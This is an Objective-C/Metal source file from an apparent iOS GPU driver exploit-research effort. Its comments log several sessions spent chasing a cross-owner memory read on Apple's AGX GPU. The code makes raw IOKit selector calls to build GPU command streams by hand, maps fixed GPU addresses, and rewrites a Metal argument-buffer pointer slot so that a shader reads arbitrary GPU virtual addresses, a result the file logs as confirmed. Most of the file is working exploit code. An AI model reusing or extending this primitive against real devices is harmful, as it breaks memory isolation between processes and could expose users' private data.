// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


// First-principles reframe (Session 19):
//   Occupancy comes from DESCRIPTOR/QUEUE creation + pool_alloc.
//   Cleanliness comes from the COMMAND CONTENT being valid.
//   These are ORTHOGONAL. The A15 event-wait command was only a CARRIER whose
//   virtue was "completion controlled from userspace" — not the number 65540.
//
//   Offline evidence on G18P: the pool_alloc caller 0x84cc1f8 takes its type
//   argument from obj+0x984 (a QUEUE-TYPE index used to index device+0x11790),
//   and obj has +0xb88/+0xc10/+0xc5c fields => obj is a COMMAND QUEUE, not a
//   per-command descriptor. The gate obj+0x1d9 is a capability bit copied at
//   queue creation from another object's +0x25d. It writes the ctx to obj+0x154.
//   AGXBlockFence (0x84eabd8 / 0x84ead00) READS +0x154 but never allocates it.
//
//   => Session 16's "SignalEvent does not occupy a slot" was measured on the
//      WRONG function (the fence prepare). The slot is a QUEUE-level resource
//      allocated on the submit path, independent of command content.
//
//   Therefore: N queues, each submitting ONE proven-clean SignalEvent, should
//   occupy N slots with zero GPU restarts. No wait command needed at all.
//
// Test:
//   A) 1 queue, 1 SignalEvent  -> baseline (clean, and does it allocate?)
//   B) N queues on ONE connection, each 1 SignalEvent -> queue-level occupancy
//   C) N connections x 1 queue each, 1 SignalEvent    -> connection-level
//   Verdict signals: recoveryCount delta (must be 0), signaledValue (must
//   advance), and submit latency (first-submit-on-a-fresh-queue should be
//   measurably slower if it allocates a ctx; later ones fast).


// RESIDENT_RACE — Session 20.
//
// First-principles decision (no user choice needed): occupancy is a MEANS,
// the cross-owner race is the GOAL. Two known contaminants must be removed
// before any negative result can be trusted:
//
//   (1) RESIDENCY EVICTION (learned from public work, and CONFIRMED absent from
//       our own code): every probe so far never calls sel 11 at all, and the
//       raw-GVA compute reader bypasses Metal residency tracking. AGX's
//       background evictor unmaps idle fixed-GVA resources within seconds, so
//       GPU reads return 0 while CPU backing is intact. That masquerades as
//       "cross-owner access failed" => our PHYS_JUDGE hits=0/64 may be a FALSE
//       NEGATIVE. Fix: hold residency through a REAL Metal resource + real
//       Metal commits, and re-verify the baseline before every round.
//
//   (2) GPU FAULT CONTAMINATION: Metal AGXCL block replay faults every time
//       (Session 16 oracle, delta=1), destroying GMMU/TLB state. Fix: apply
//       pressure with the PROVEN-CLEAN bulk primitive from Session 19
//       (N queues x SignalEvent, 512/512 clean, zero restarts).
//
// Design: use ordinary Metal buffers (not raw fixed GVA) so residency is
// tracked by Metal itself. A victim buffer holds a canary. Many external
// connections apply clean queue pressure. Between rounds we run a real Metal
// compute pass that reads the victim buffer, and we ALWAYS first re-verify a
// control read of our own buffer. Only rounds with a verified-good baseline
// count. We report cross-owner hits AND baseline validity separately, so a
// zero-hit result can be distinguished from an evicted/invalid measurement.

static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}


// ARGBUF_GVA — Session 21. The bottleneck was mis-stated by us.
//
// FIRST-PRINCIPLES REFRAME (external evidence, not guesswork):
//   "clean"      = property of WHERE THE COMMAND STREAM COMES FROM
//   "reads mem"  = property of WHERE THE DATA POINTER COMES FROM
// These are ORTHOGONAL. We kept hunting for one command id satisfying both,
// which is the same carrier-vs-property error corrected in Session 19.
//
// External fine-grained sources pulled this round:
//  - Kurt-228/ios27-research docs/agx_queue_execution.md §8.6 (final verdict):
//    a hand-built raw sel-25 stream can NEVER execute. The packed device
//    command stream grammar lives ONLY in the AGXMetal userland encoders;
//    the kext's parseAndValidate checks bounds/counters, not semantics.
//    => decoding id=2/id=4 layouts further is a dead end. Stop.
//  - Kurt-228 docs/agx_blit_stream.md: even Metal's blit COPY is a CDM compute
//    dispatch running the built-in MSL kernel copy_buffer; src/dst GPUVAs ride
//    in a driver table. So "a GPU command that reads memory" IS a compute pass.
//  - kevinisgoated24-spec/KernelResearch metal_fuzz.swift: Metal argument
//    buffers ENCODE GPU RESOURCE HANDLES = raw 64-bit buffer GPU VAs. A shader
//    reading through the argument buffer makes the GPU dereference those VAs.
//  - rowanwang67 runtime_validation/UAT_DEKKER...: sel 8 with inb+32 (requested
//    GVA) and inb+40 (length) non-zero triggers IOGPUResource::mapAtAddressLength
//    fixed-address mapping; they then read those fixed GVAs with GPU COMPUTE.
//    Accepted fixed-GVA window on p_uc: [0x1600000000, 0x8000000000), high
//    alignment (4GB multiples pass). sel 11 mode 5 = make-resident.
//
// => THE ANSWER: generate the command stream with the LEGAL Metal encoder
//    (so it executes cleanly), and supply the address by rewriting the
//    argument buffer's .pointer slot to our raw GVA (so it reads OUR address).
//    Two orthogonal properties satisfied by two different means. No new
//    kernel command id needed, no entitlement, no KRW.
//
// This probe PROVES the mechanism in stages, each with a hard gate:
//   P0  argument-buffer pointer slot really is a raw GPU VA (sentinel scan)
//   P1  baseline: shader reads through argBuf -> must return our own canary
//   P2  rewrite the slot to a SECOND buffer's VA -> must return THAT canary
//       (proves the GPU dereferences the slot value, not a cached binding)
//   P3  fixed-GVA raw resource via sel 8 (inb+32/+40), then rewrite slot to it
//       -> real GPU read of a raw fixed GVA, clean, no block replay.
// Every stage checks recoveryCount delta and command-buffer status.

static id<MTLComputePipelineState> gArgPSO;

static int setupArgPSO(void) {
    // Shader dereferences the pointer INSIDE the argument buffer.
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "struct Args { device const uint* p; };\n"
                     "kernel void rd(device Args& a [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = a.p[gid];\n"
                     "}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[gDev newLibraryWithSource:src options:nil error:&err];
    if(!lib){ logline("argPSO lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn=[lib newFunctionWithName:@"rd"];
    if(!fn) return -1;
    gArgPSO=[gDev newComputePipelineStateWithFunction:fn error:&err];
    if(!gArgPSO){ logline("argPSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Read N uints THROUGH the argument buffer into dst. Legal Metal submission.
static int argRead(id<MTLBuffer> argBuf, id<MTLBuffer> dst, NSUInteger n, int* outStatus){
    id<MTLCommandBuffer> cb=[gMQ commandBuffer];
    id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
    [en setComputePipelineState:gArgPSO];
    [en setBuffer:argBuf offset:0 atIndex:0];
    [en setBuffer:dst offset:0 atIndex:1];
    // make both the argBuf and dst resident; the TARGET is reached only via the
    // encoded pointer, which is exactly the mechanism under test.
    [en useResource:argBuf usage:MTLResourceUsageRead];
    NSUInteger tg=MIN((NSUInteger)64,n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    if(outStatus) *outStatus=(int)cb.status;
    return (cb.status==MTLCommandBufferStatusCompleted)?0:-1;
}

static void run(void){
    NSString *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"argbuf_gva.log"] UTF8String],"w");
    logline("ARGBUF_GVA begin — clean Metal stream + raw GVA via argument-buffer pointer\n");
    if(setupMetal()!=0){logline("Metal setup fail\n");fclose(lf);_exit(1);}
    if(setupArgPSO()!=0){logline("argPSO fail\n");fclose(lf);_exit(1);}
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!svc){logline("no svc\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    logline("recovery baseline=%llu argBufTier=%ld\n",(unsigned long long)r0,(long)gDev.argumentBuffersSupport);

    const NSUInteger N=256; const size_t BYTES=N*sizeof(uint32_t);
    const uint32_t CAN_A=0xAAAA0000u, CAN_B=0xBBBB0000u;

    id<MTLBuffer> bufA=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> bufB=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> dst =[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    if(!bufA||!bufB||!dst){logline("alloc fail\n");fclose(lf);_exit(1);}
    for(NSUInteger i=0;i<N;i++){ ((uint32_t*)bufA.contents)[i]=CAN_A|i; ((uint32_t*)bufB.contents)[i]=CAN_B|i; }

    // ---- P0: build argument buffer with ONE .pointer slot, sentinel-scan ----
    MTLArgumentDescriptor* d=[MTLArgumentDescriptor argumentDescriptor];
    d.index=0; d.dataType=MTLDataTypePointer; d.access=MTLArgumentAccessReadOnly;
    id<MTLArgumentEncoder> ae=[gDev newArgumentEncoderWithArguments:@[d]];
    if(!ae){logline("argEncoder nil\n");fclose(lf);_exit(1);}
    NSUInteger encLen=ae.encodedLength;
    id<MTLBuffer> argBuf=[gDev newBufferWithLength:MAX(encLen,(NSUInteger)64) options:MTLResourceStorageModeShared];
    memset(argBuf.contents,0x55,argBuf.length);
    [ae setArgumentBuffer:argBuf offset:0];
    [ae setBuffer:bufA offset:0 atIndex:0];
    uint8_t* ap=(uint8_t*)argBuf.contents;
    int ptrOff=-1;
    logline("P0 encodedLength=%lu slots:\n",(unsigned long)encLen);
    for(NSUInteger q=0;q*8<argBuf.length;q++){
        uint64_t v=*(uint64_t*)(ap+q*8);
        if(v!=0x5555555555555555ULL){
            logline("P0   argBuf[+%lu]=%#llx\n",(unsigned long)(q*8),(unsigned long long)v);
            if(ptrOff<0) ptrOff=(int)(q*8);
        }
    }
    logline("P0 pointer slot offset=%d\n",ptrOff);
    if(ptrOff<0){logline("P0 FAIL no encoded slot\n");fclose(lf);_exit(2);}
    uint64_t slotA=*(uint64_t*)(ap+ptrOff);
    logline("P0 slot holds %#llx (a raw GPU VA, low 48=%#llx)\n",
            (unsigned long long)slotA,(unsigned long long)(slotA&0xffffffffffffULL));

    // ---- P1: baseline read through argBuf -> must be CAN_A ----
    memset(dst.contents,0,BYTES);
    uint64_t p1a=readRecoveryCount(); int st1=0;
    int ok1=argRead(argBuf,dst,N,&st1);
    uint32_t* dp=(uint32_t*)dst.contents;
    int hitA=0; for(NSUInteger i=0;i<N;i++) if(dp[i]==(CAN_A|i)) hitA++;
    uint64_t p1b=readRecoveryCount();
    logline("P1 baseline: cb=%d status=%d hitA=%lu/%lu dst0=%08x recDelta=%lld\n",
            ok1,st1,(unsigned long)hitA,(unsigned long)N,dp[0],(long long)(p1b-p1a));
    if(hitA!=(int)N){logline("P1 GATE FAIL — cannot trust later stages\n");fclose(lf);_exit(3);}

    // ---- P2: rewrite slot to bufB's VA. Encoder gave us A's VA; B's VA is
    //      obtainable by encoding B into a scratch arg buffer. ----
    id<MTLBuffer> scratch=[gDev newBufferWithLength:MAX(encLen,(NSUInteger)64) options:MTLResourceStorageModeShared];
    memset(scratch.contents,0x55,scratch.length);
    id<MTLArgumentEncoder> ae2=[gDev newArgumentEncoderWithArguments:@[d]];
    [ae2 setArgumentBuffer:scratch offset:0];
    [ae2 setBuffer:bufB offset:0 atIndex:0];
    uint64_t slotB=*(uint64_t*)((uint8_t*)scratch.contents+ptrOff);
    logline("P2 bufB encoded VA=%#llx (delta vs A=%lld)\n",
            (unsigned long long)slotB,(long long)(slotB-slotA));
    *(uint64_t*)(ap+ptrOff)=slotB;          // <-- the whole trick
    memset(dst.contents,0,BYTES);
    uint64_t p2a=readRecoveryCount(); int st2=0;
    int ok2=argRead(argBuf,dst,N,&st2);
    int hitB=0,hitA2=0; for(NSUInteger i=0;i<N;i++){ if(dp[i]==(CAN_B|i))hitB++; else if(dp[i]==(CAN_A|i))hitA2++; }
    uint64_t p2b=readRecoveryCount();
    logline("P2 REWRITTEN->B: cb=%d status=%d hitB=%d hitA=%d dst0=%08x recDelta=%lld\n",
            ok2,st2,hitB,hitA2,dp[0],(long long)(p2b-p2a));
    logline("P2 VERDICT: %s\n", (hitB==(int)N)?
            "GPU dereferences the encoded pointer -> ARBITRARY-GVA READ CONFIRMED":
            "slot rewrite did NOT redirect the read");

    // ---- P3: fixed-GVA raw resource, then read it through the same slot ----
    RawConn rc;
    if(openRaw(svc,&rc)!=0){logline("P3 openRaw fail\n");fclose(lf);_exit(1);}
    // sel 8 with requested GVA at inb+32 and length at inb+40 (external ABI).
    const uint64_t candidates[]={0x2000000000ULL,0x1800000000ULL,0x3000000000ULL};
    uint64_t fixedGVA=0, cpuAlias=0; uint32_t fixedRid=0;
    for(int ci=0;ci<3;ci++){
        uint8_t rIn[0x100]={0};
        const uint8_t bb[]={0x00,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
        memcpy(rIn,bb,sizeof(bb));
        uint64_t sz=0x40000;
        *(uint64_t*)(rIn+0x20)=candidates[ci];   // requested GVA
        *(uint64_t*)(rIn+0x28)=sz;               // length
        *(uint64_t*)(rIn+0x38)=sz; *(uint64_t*)(rIn+0x40)=sz; *(uint64_t*)(rIn+0x48)=sz;
        uint8_t rOut[0x200]={0}; size_t rOutSz=0x200;
        kern_return_t kr=IOConnectCallMethod(rc.c,8,NULL,0,rIn,0x100,NULL,NULL,rOut,&rOutSz);
        uint64_t g=*(uint64_t*)rOut, c=*(uint64_t*)(rOut+8);
        uint32_t rid=*(uint32_t*)(rOut+0x24);
        logline("P3 sel8 req=%#llx kr=%#x -> gva=%#llx cpu=%#llx rid=%u %s\n",
                (unsigned long long)candidates[ci],kr,(unsigned long long)g,
                (unsigned long long)c,rid,(g==candidates[ci])?"EXACT":"");
        if(kr==KERN_SUCCESS&&rid&&g){ fixedGVA=g; cpuAlias=c; fixedRid=rid; break; }
    }
    if(!fixedRid){logline("P3 no fixed-GVA resource; mechanism already proven in P2\n");
        logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)readRecoveryCount(),
                (long long)(readRecoveryCount()-r0)); fclose(lf);_exit(0);}
    const uint32_t CAN_R=0xCCCC0000u;
    if(cpuAlias){ for(int i=0;i<(int)N;i++) ((uint32_t*)cpuAlias)[i]=CAN_R|i; }
    // make resident via sel 11 mode 5 (external ABI: mode 5 = make-resident)
    for(uint64_t mode=5;mode<=5;mode++){
        uint64_t si[2]={fixedRid,mode};
        kern_return_t kr=IOConnectCallMethod(rc.c,11,si,2,NULL,0,NULL,NULL,NULL,NULL);
        logline("P3 sel11{rid,5} kr=%#x\n",kr);
    }
    *(uint64_t*)(ap+ptrOff)=fixedGVA;
    memset(dst.contents,0,BYTES);
    uint64_t p3a=readRecoveryCount(); int st3=0;
    int ok3=argRead(argBuf,dst,N,&st3);
    int hitR=0,zero=0,oth=0;
    for(NSUInteger i=0;i<N;i++){ uint32_t v=dp[i];
        if(v==(CAN_R|i))hitR++; else if(v==0)zero++; else oth++; }
    uint64_t p3b=readRecoveryCount();
    logline("P3 FIXED-GVA %#llx: cb=%d status=%d hitRaw=%d zero=%d other=%d dst0=%08x recDelta=%lld\n",
            (unsigned long long)fixedGVA,ok3,st3,hitR,zero,oth,dp[0],(long long)(p3b-p3a));
    logline("P3 VERDICT: %s\n", (hitR==(int)N)?
        "CLEAN GPU READ OF RAW FIXED GVA CONFIRMED — bottleneck resolved":
        (zero==(int)N?"all zero -> residency/eviction, NOT a cross-owner negative":
                      "partial/other -> inspect before concluding"));
    uint64_t rZ=readRecoveryCount();
    logline("FINAL recovery=%llu totalDelta=%lld\n",(unsigned long long)rZ,(long long)(rZ-r0));
    logline("ARGBUF_GVA done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
